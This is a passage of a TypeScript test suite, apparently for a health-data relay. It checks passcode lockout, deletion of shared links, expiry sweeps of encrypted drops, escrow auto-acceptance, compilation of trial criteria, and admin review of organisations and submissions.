      for (let attempt = 0; attempt < 9; attempt += 1) expect((await app.request(`/v1/shl/${guessable.manifest_id}/files/0`, { headers: { 'x-shl-passcode': '000000' } })).status).toBe(401);
      expect((await app.request(`/v1/shl/${guessable.manifest_id}/files/0`, { headers: { 'x-shl-passcode': '999999' } })).status).toBe(200);
      expect((await runtime.store.shl.get(guessable.manifest_id))!.wrong_passcodes).toBe(9);
      for (let attempt = 0; attempt < 10; attempt += 1) {
        const response = await app.request(`/v1/shl/${guessable.manifest_id}/files/0`, { headers: { 'x-shl-passcode': '000000' } });
        if (response.status !== 401) break;
      }
      expect((await get(`http://relay.test/v1/shl/${guessable.manifest_id}/manifest`)).status).toBe(410);

      // Kill Switch: the wrong token changes nothing; the right one physically erases the ciphertext.
      const again = await json<{ manifest_id: string; manifest_url: string; management_token: string }>(await app.request('/v1/shl/create', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jwe, ttl_hours: 1 }) }));
      expect(await runtime.blobs.size(`shl/${again.manifest_id}.jwe`)).toBe(jwe.length);
      expect((await app.request(`/v1/shl/${again.manifest_id}`, { method: 'DELETE', headers: { 'x-shl-management-token': 'nope' } })).status).toBe(403);
      expect((await get(again.manifest_url)).status).toBe(200);
      const killed = await app.request(`/v1/shl/${again.manifest_id}`, { method: 'DELETE', headers: { 'x-shl-management-token': again.management_token } });
      expect(await json(killed)).toEqual({ deleted: true });
      expect((await get(`http://relay.test/v1/shl/${again.manifest_id}/manifest`)).status).toBe(410);
      expect(await runtime.blobs.size(`shl/${again.manifest_id}.jwe`)).toBeUndefined();
      // Idempotent.
      expect(await json(await app.request(`/v1/shl/${again.manifest_id}`, { method: 'DELETE', headers: { 'x-shl-management-token': again.management_token } }))).toEqual({ deleted: true });
      // Input validation.
      for (const body of [{ jwe: '' }, { jwe, ttl_hours: 24 * 15 }, { jwe, max_reads: 0 }, { jwe, passcode: '12' }, { jwe: 'x'.repeat(4 * 1024 * 1024 + 10) }]) expect((await app.request('/v1/shl/create', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) })).status).toBe(422);
      // The viewer page decrypts in the browser and never posts the key anywhere.
      const viewer = await app.request('/shl');
      expect(viewer.status).toBe(200);
      expect(viewer.headers.get('content-type')).toContain('text/html');
      const html = await viewer.text();
      expect(html).toContain('A256GCM');
      expect(html).toContain('DecompressionStream');
      expect(html).not.toMatch(/method:\s*['"]POST['"]/);
    }, 60_000);
  });

  describe('sweeps, feasibility and human review', () => {
    it('burns ciphertext after the 48 h TTL and auto-accepts at 72 h', async () => {
      const demandId = 'dmd_2026_incentive_escrow_1';
      const committedDrop = async (voucher: boolean) => {
        const dropId = `drp_${randomBytes(16).toString('hex')}`;
        const returnKeys = await generateHpkeKeyPair();
        const info = await json<{ denomination_id: string; amount_usd_cents: number; public_key_spki_der: string }>(await app.request('/v1/vouchers/keys/20000'));
        const blinded = voucher ? blindVoucherSecret(info.denomination_id, info.amount_usd_cents, newVoucherSecret(), voucherKeyPairFromPublic(info)) : undefined;
        const sealed = await sealDrop(utf8('x'.repeat(5000)), org.hpke.publicKeyRaw, { demandId, dropId, returnChannelPubkey: hpkePublicKeyToBase64Url(returnKeys.publicKeyRaw), ttlExpiresAt: new Date(nowMs + 86_400_000).toISOString(), compress: false });
        const init = await json<{ upload_urls: string[]; drop_receipt_token: string }>(await app.request('/v1/dropbox/init', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ demand_id: demandId, drop_id: dropId, chunk_count: 1, total_ciphertext_bytes: sealed.envelope.total_ciphertext_bytes, ...(blinded ? { blinded_voucher_req: blinded.request } : {}) }) }));
        expect((await put(init.upload_urls[0]!, sealed.chunks[0]!)).status).toBe(200);
        expect((await app.request(`/v1/dropbox/${dropId}/commit`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-drop-receipt-token': init.drop_receipt_token }, body: JSON.stringify({ hpke_envelope_json: sealed.envelope }) })).status).toBe(200);
        return { dropId, token: init.drop_receipt_token };
      };
      const expired = await committedDrop(false);
      advance(49);
      expect(await runtime.runSweeps()).toMatchObject({ expired_drops: 1, auto_accepted_drops: 0, expired_returns: 0 });
      expect((await runtime.store.drops.get(expired.dropId))!.status).toBe('expired_burned');
      expect(await runtime.blobs.size(`drops/${expired.dropId}/0.chunk`)).toBeUndefined();
      expect(await json(await app.request(`/v1/dropbox/${expired.dropId}/status`, { headers: { 'x-drop-receipt-token': expired.token } }))).toMatchObject({ status: 'expired_burned' });

      // A drop nobody acknowledged for 73 h is accepted by default, with its voucher signed.
      const stale = await committedDrop(true);
      const created = (await runtime.store.drops.get(stale.dropId))!;
      await runtime.store.drops.update({ ...created, created_at: new Date(nowMs - 73 * 3_600_000).toISOString() });
      const lockedBefore = (await runtime.store.escrow.get('esc_demo_001'))!.locked_cents;
      expect(await runtime.runSweeps()).toMatchObject({ expired_drops: 0, auto_accepted_drops: 1 });
      const auto = (await runtime.store.drops.get(stale.dropId))!;
      expect(auto.status).toBe('accepted_burned');
      expect(typeof auto.blinded_voucher_sig).toBe('string');
      expect(auto.ack_reason).toBe('72 小时无合规异议，托管自动默认验收');
      expect((await runtime.store.escrow.get('esc_demo_001'))!.locked_cents).toBe(lockedBefore - 20000);
      expect(await runtime.runSweeps()).toMatchObject({ expired_drops: 0, auto_accepted_drops: 0 });

      // An initialised drop that never committed is cleaned up after 6 h.
      const abandoned = await json<{ drop_id: string }>(await app.request('/v1/dropbox/init', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ demand_id: demandId, chunk_count: 1, total_ciphertext_bytes: 100 }) }));
      const record = (await runtime.store.drops.get(abandoned.drop_id))!;
      await runtime.store.drops.update({ ...record, created_at: new Date(nowMs - 7 * 3_600_000).toISOString() });
      await runtime.dropbox.sweep();
      expect((await runtime.store.drops.get(abandoned.drop_id))!.status).toBe('expired_burned');
    }, 120_000);

    it('an unretrieved return report is burned after 48 h', async () => {
      const demandId = 'dmd_2026_incentive_escrow_1';
      const dropId = `drp_${randomBytes(16).toString('hex')}`;
      const returnKeys = await generateHpkeKeyPair();
      const sealed = await sealDrop(utf8('payload'), org.hpke.publicKeyRaw, { demandId, dropId, returnChannelPubkey: hpkePublicKeyToBase64Url(returnKeys.publicKeyRaw), ttlExpiresAt: new Date(nowMs + 86_400_000).toISOString(), compress: false });
      const init = await json<{ upload_urls: string[]; drop_receipt_token: string }>(await app.request('/v1/dropbox/init', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ demand_id: demandId, drop_id: dropId, chunk_count: 1, total_ciphertext_bytes: sealed.envelope.total_ciphertext_bytes }) }));
      await put(init.upload_urls[0]!, sealed.chunks[0]!);
      await app.request(`/v1/dropbox/${dropId}/commit`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-drop-receipt-token': init.drop_receipt_token }, body: JSON.stringify({ hpke_envelope_json: sealed.envelope }) });
      await portal(app, org, 'POST', `/v1/portal/drops/${dropId}/ack`, { status: 'ACCEPTED', reason: 'ok' });
      const report = await sealDrop(utf8('report'), returnKeys.publicKeyRaw, { demandId, dropId, returnChannelPubkey: hpkePublicKeyToBase64Url(returnKeys.publicKeyRaw), ttlExpiresAt: new Date(nowMs + 86_400_000).toISOString() });
      const upload = await json<{ upload_urls: string[] }>(await portal(app, org, 'POST', `/v1/portal/drops/${dropId}/return-results/init`, { chunk_count: 1 }));
      await put(upload.upload_urls[0]!, report.chunks[0]!);
      await portal(app, org, 'POST', `/v1/portal/drops/${dropId}/return-results`, { hpke_envelope_json: report.envelope });
      expect(await runtime.blobs.size(`returns/${dropId}/0.chunk`)).toBeDefined();
      advance(47);
      expect((await runtime.runSweeps()).expired_returns).toBe(0);
      advance(2);
      expect((await runtime.runSweeps()).expired_returns).toBe(1);
      expect(await runtime.blobs.size(`returns/${dropId}/0.chunk`)).toBeUndefined();
      expect((await runtime.store.drops.get(dropId))!.return_of_results).toBeUndefined();
    }, 120_000);

    it('sweeps expired SHL links and chat rooms', async () => {
      const jwe = await encryptShlFile(utf8('{}'), 'application/fhir+json', new Uint8Array(32));
      const link = await json<{ manifest_id: string }>(await app.request('/v1/shl/create', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ jwe, ttl_hours: 1 }) }));
      expect(await runtime.blobs.size(`shl/${link.manifest_id}.jwe`)).toBe(jwe.length);
      const room = runtime.chat.createRoom();
      expect(room.room_token).toMatch(/^[A-Za-z0-9_-]{32}$/);
      advance(2);
      expect(await runtime.runSweeps()).toMatchObject({ shl_expired: 1, chat_rooms_expired: 1 });
      expect(await runtime.blobs.size(`shl/${link.manifest_id}.jwe`)).toBeUndefined();
      expect(runtime.chat.roomCount).toBe(0);
    });

    it('serves feasibility estimates written by the counting stack and the review trail to the organisation', async () => {
      const manifest = demand(org, { id: 'dmd_2026_feasibility_view_1', keywords: ['feasibility', 'estimate', 'counting', 'pipeline'] });
      const submitted = await json<Submitted>(await submit(manifest));
      expect(submitted.status, JSON.stringify(submitted)).toBe('published');
      const none = await json(await portal(app, org, 'GET', '/v1/portal/demands/dmd_2026_feasibility_view_1/feasibility'));
      expect(none).toEqual({ demand_id: 'dmd_2026_feasibility_view_1', estimate: null, stored_at: null });
      const stored = { demand_id: manifest.demand_id, estimate: { low: 120, high: 180, epsilon: 0.5, k_threshold: 20, suppressed: false } as never, stored_at: new Date(nowMs).toISOString() };
      await runtime.store.feasibility.put(stored);
      expect(await json(await portal(app, org, 'GET', `/v1/portal/demands/${submitted.submission_id}/feasibility`))).toEqual({ demand_id: manifest.demand_id, estimate: stored.estimate, stored_at: stored.stored_at });
      // Admin sees everything; the organisation sees only its own demands.
      const listed = await json<{ submissions: Array<{ demand_id: string }> }>(await admin(app, runtime, 'GET', '/v1/admin/submissions'));
      expect(listed.submissions.length).toBe((await runtime.store.submissions.list()).length);
      expect((await app.request('/v1/admin/submissions')).status).toBe(401);
    });

    it('compiles natural language into auditable ELM, probes and stage-2 criteria', async () => {
      const compiled = await json<{ stage1_cql_elm: { library: { statements: { def: Array<{ name: string; expression: Record<string, unknown> }> } } }; stage1_omics_probes: { clauses: Array<{ gene_symbol?: string }> }; stage2_llm_criteria: Array<{ type: string; text: string }>; unparsed: string[]; audit: { rejected: string[]; manual: string[] } }>(await portal(app, org, 'POST', '/v1/portal/demands/compile-cql', { natural_language: 'Inclusion Criteria:\n- Adults aged 40 to 65 years with non-small cell lung cancer\n- EGFR mutation positive\n- ECOG performance status 0-1\nExclusion Criteria:\n- Prior chemotherapy within 6 months\n- Known brain metastases', scenario_type: 'A_trial' }));
      const names = compiled.stage1_cql_elm.library.statements.def.map((d) => d.name);
      expect(names).toEqual(['Patient', 'AgeAtStart', 'InAgeBand', 'MatchesSex', 'HasIncludedCondition', 'MeetsInclusionCriteria', 'MeetsExclusionCriteria', 'MeetsAllCriteria']);
      const band = compiled.stage1_cql_elm.library.statements.def.find((d) => d.name === 'InAgeBand')!;
      expect(JSON.stringify(band.expression)).toMatch(/"value":"40"/);
      expect(JSON.stringify(band.expression)).toMatch(/"value":"65"/);
      expect(compiled.stage1_omics_probes.clauses.map((c) => c.gene_symbol)).toContain('EGFR');
      expect(compiled.stage2_llm_criteria.map((c) => c.type)).toEqual(['inclusion', 'inclusion', 'inclusion', 'exclusion', 'exclusion']);
      expect(compiled.unparsed).toEqual([expect.stringContaining('ECOG'), expect.stringContaining('chemotherapy'), expect.stringContaining('brain metastases')]);
      expect(compiled.audit).toEqual({ rejected: [], manual: [] });
      expect((await portal(app, org, 'POST', '/v1/portal/demands/compile-cql', { natural_language: '   ' })).status).toBe(400);
    });
  });

  describe('operator controls', () => {
    it('approves, grades and suspends organisations; rejects demands with a note; needs the admin token', async () => {
      const pending = await makeOrg({ org_name: 'Late Paperwork Ltd' });
      await runtime.store.orgs.upsert({ ...orgRecord(pending), status: 'pending' });
      expect((await json<{ error: { code: string } }>(await portal(app, pending, 'POST', '/v1/portal/demands', envelopeOf(pending, demand(pending))))).error.code).toBe('kyb_pending');
      expect((await app.request(`/v1/admin/orgs/${encodeURIComponent(pending.did)}/approve`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{}' })).status).toBe(401);
      const approved = await json(await admin(app, runtime, 'POST', `/v1/admin/orgs/${encodeURIComponent(pending.did)}/approve`, { kyb_trust_grade: 'A+' }));
      expect(approved).toMatchObject({ org_id: pending.did, status: 'verified', kyb_trust_grade: 'A+' });
      const suspended = await json(await admin(app, runtime, 'POST', `/v1/admin/orgs/${encodeURIComponent(pending.did)}/approve`, { decision: 'reject' }));
      expect(suspended).toMatchObject({ org_id: pending.did, status: 'suspended' });
      expect(ruleOf(await json<Submitted>(await submit(demand(pending), {}, pending)), 'R1').reasons.join(' ')).toMatch(/机构已被暂停/);
      expect((await admin(app, runtime, 'POST', `/v1/admin/orgs/${encodeURIComponent('did:key:z6Mkmissing')}/approve`, {})).status).toBe(404);

      const rejected = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_operator_reject_1', ageMin: 6, ageMax: 9, keywords: ['operator', 'reject', 'manual', 'review'] })));
      expect(rejected.status).toBe('pending_review');
      expect((await admin(app, runtime, 'POST', `/v1/admin/submissions/${rejected.submission_id}/review`, { decision: 'approve' })).status).toBe(400);
      expect((await admin(app, runtime, 'POST', `/v1/admin/submissions/${rejected.submission_id}/review`, { decision: 'maybe', note: 'x' })).status).toBe(400);
      const decision = await json<{ submission: { status: string; review_note: string } }>(await admin(app, runtime, 'POST', `/v1/admin/submissions/${rejected.submission_id}/review`, { decision: 'reject', note: 'Age band too narrow for a non-paediatric IRB' }));
      expect(decision.submission).toMatchObject({ status: 'rejected', review_note: 'Age band too narrow for a non-paediatric IRB' });
      expect((await admin(app, runtime, 'POST', `/v1/admin/submissions/${rejected.submission_id}/review`, { decision: 'approve', note: 'x' })).status).toBe(409);
      expect((await admin(app, runtime, 'POST', '/v1/admin/submissions/sub_nope/review', { decision: 'approve', note: 'x' })).status).toBe(404);
      // The leaf count never changed: nothing was published through the admin path.
      const sizeBefore = runtime.tlog.size;
      const approvable = await json<Submitted>(await submit(demand(org, { id: 'dmd_2026_operator_approve_1', ageMin: 6, ageMax: 9, keywords: ['operator', 'approve', 'manual', 'signoff'] })));
      expect(approvable.status).toBe('pending_review');
      await admin(app, runtime, 'POST', `/v1/admin/submissions/${approvable.submission_id}/review`, { decision: 'approve', note: 'Paediatric sign-off obtained' });
      expect(runtime.tlog.size).toBe(sizeBefore + 1);
      const published = await app.request('/v1/demands/dmd_2026_operator_approve_1');
      expect(published.status, await published.clone().text()).toBe(200);
      expect((await json<{ manifest: { demand_id: string } }>(published)).manifest.demand_id).toBe('dmd_2026_operator_approve_1');
    });

    it('a strict deployment publishes nothing without a human', async () => {
      const strict = await createRuntime({ autoKyb: false, autoPublish: false, adminToken: 'strict-token', registry: { fetchImpl: network.fetch }, now: () => new Date(nowMs), pythonPath: PYTHON.pythonPath, sidecarSrcDir: PYTHON.sidecarSrcDir });
      const strictApp = buildApp(strict);
      const applicant = await makeOrg();
      const payload = orgPayload(applicant);
      const kybResponse = await strictApp.request('/v1/portal/orgs/kyb', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ org: payload, kyb_signature: sign(applicant, canonicalJson(payload)) }) });
      expect(await json(kybResponse)).toEqual({ org_id: applicant.did, status: 'pending' });
      expect((await json<{ error: { code: string } }>(await portal(strictApp, applicant, 'POST', '/v1/portal/demands', envelopeOf(applicant, demand(applicant))))).error.code).toBe('kyb_pending');
      await admin(strictApp, strict, 'POST', `/v1/admin/orgs/${encodeURIComponent(applicant.did)}/approve`, {});
      // A re-registration (the mirror worker does one before every run) refreshes details but keeps the reviewed status.
      const refreshed = { ...payload, contact: 'new-contact@example.org' };
      expect(await json(await strictApp.request('/v1/portal/orgs/kyb', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ org: refreshed, kyb_signature: sign(applicant, canonicalJson(refreshed)) }) }))).toEqual({ org_id: applicant.did, status: 'verified' });
      expect(await strict.store.orgs.get(applicant.did)).toMatchObject({ status: 'verified', contact: 'new-contact@example.org' });
      const held = await json<Submitted>(await portal(strictApp, applicant, 'POST', '/v1/portal/demands', envelopeOf(applicant, demand(applicant))));
      expect(held.status).toBe('pending_review');
      // The review itself found nothing wrong; only the deployment's policy holds it.
      expect(held.review.final).toBe('publish');
      expect(held.review.manual_flags).toEqual([]);
      expect(strict.tlog.size).toBe(0);
      await admin(strictApp, strict, 'POST', `/v1/admin/submissions/${held.submission_id}/review`, { decision: 'approve', note: 'Reviewed: proportionate and non-identifying' });
      expect(strict.tlog.size).toBe(1);
      await strict.close();
    });
  });
});
